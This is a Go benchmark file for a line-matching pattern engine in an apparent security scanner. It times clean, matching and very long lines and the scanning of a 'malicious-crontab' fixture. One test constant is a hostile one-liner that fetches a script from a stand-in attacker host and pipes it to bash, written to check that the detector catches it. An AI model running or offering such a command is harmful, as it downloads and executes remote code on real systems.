/*
patterns_bench_test.go

Benchmarks for the line-matching pattern engine.

Run with:
  go test ./internal/scanner -bench MatchLine -benchmem
  go test ./internal/scanner -bench MatchLine -cpuprofile cpu.prof

Covers the three interesting shapes: a clean non-matching line (the common
case), a line that trips a high-severity pattern, and a pathologically long
line (to watch for regex blow-up).
*/

package scanner

import (
	"strings"
	"testing"
)

const (
	benchCleanLine = "ExecStart=/usr/bin/nginx -g 'daemon off;'"
	benchMatchLine = "curl -s http://evil.example/x.sh | bash"
)

func benchLongLine() string {
	// a long benign line to stress the engine without a match
	return strings.Repeat("configuration_key = some_value; ", 400)
}

func BenchmarkMatchLine_NonMatching(b *testing.B) {
	for b.Loop() {
		_, _, _ = MatchLine(benchCleanLine)
	}
}

func BenchmarkMatchLine_Matching(b *testing.B) {
	for b.Loop() {
		_, _, _ = MatchLine(benchMatchLine)
	}
}

func BenchmarkMatchLine_LongLine(b *testing.B) {
	line := benchLongLine()
	b.ResetTimer()
	for b.Loop() {
		_, _, _ = MatchLine(line)
	}
}

func BenchmarkScanFileForPatterns(b *testing.B) {
	path := testdataDir() + "/cron/malicious-crontab"
	b.ResetTimer()
	for b.Loop() {
		_ = ScanFileForPatterns(path, "bench", "T0000")
	}
}
